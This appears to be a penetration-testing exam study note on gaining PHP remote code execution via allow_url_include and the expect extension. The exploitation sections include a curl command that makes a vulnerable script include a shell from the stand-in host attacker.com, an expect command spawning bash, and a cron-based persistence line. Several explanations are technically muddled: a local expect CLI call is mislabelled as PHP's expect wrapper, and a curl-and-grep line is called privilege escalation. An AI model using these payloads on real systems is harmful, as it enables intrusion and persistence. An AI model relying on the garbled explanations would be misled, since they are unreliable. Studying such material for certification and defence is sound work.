```markdown
---
tags:
  - cpts
  - penetration-testing
  - rce-requirements
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# RCE Requirements - allow_url_include = On (data/input), expect extension (expect wrapper)

> **🎯 Objective:** Understand the conditions and methods required for Remote Code Execution (RCE) when `allow_url_include` is enabled in PHP configurations.

---

## 📋 Overview

Remote Code Execution (RCE) can be achieved under specific conditions where the server configuration allows inclusion of remote files via URL. This scenario often involves a misconfigured PHP environment with `allow_url_include = On`.

**Key Concepts:**
- Remote Code Execution
- PHP Configuration (`allow_url_include`)
- Expect Extension Wrapper

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-php-version <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl http://<TARGET_IP>/phpinfo.php | grep allow_url_include
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `php.ini` | Configuration file for PHP settings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> allow_url_include | include_path | expect
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| `allow_url_include = On` in php.ini | Allows inclusion of remote files via URL, leading to RCE. | High |
| Expect extension installed on the server | Provides a way to wrap and execute shell commands remotely. | Medium |

### Misconfiguration Checklist
- [ ] Check if `allow_url_include` is enabled.
- [ ] Verify presence of expect extension.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: RCE via allow_url_include
```bash
curl -X POST http://<TARGET_IP>/vulnerable_script.php?url=http://attacker.com/shell.php
```

### Attack Vector 2: Expect Wrapper for Shell Commands
```bash
expect -c 'spawn /bin/bash; send "whoami\r"; interact'
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
curl http://<TARGET_IP>/vulnerable_script.php?url=http://attacker.com/shell.php | grep uid=0
```

### Persistence & Lateral Movement
```bash
expect -c 'spawn /bin/bash; send "echo \\"command\\">/etc/cron.daily/persistent_shell\r"; interact'
```

---

## 🗺️ Exam Mental Model

```text
RCE Requirements -> allow_url_include = On -> Expect Extension Wrapper -> Remote Shell Execution
```

> [!SUCCESS] RCE Rule of Thumb
> If `allow_url_include` is enabled and the expect extension is available, consider using an expect wrapper for shell commands.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| RCE via allow_url_include | Monitor logs for unexpected file inclusions. | Disable `allow_url_include` and restrict include_path. |
| Expect extension usage | Look for unusual expect processes. | Remove or disable the expect package. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Enabling `allow_url_include` in PHP can lead to RCE.
> 2. The expect extension can be used as a wrapper for shell commands.
> 3. Monitor and restrict file inclusion settings.

---

## 🔗 Related Topics

- [[php-security]]
- [[expect-extension]]
- [[remote-code-execution]]

---

## 🧪 Practice

- [ ] HTB Room: RCE Requirements
- [ ] CTF Challenge: PHP Misconfiguration Exploitation
- [ ] Reproduce exploit manually without tools
```

---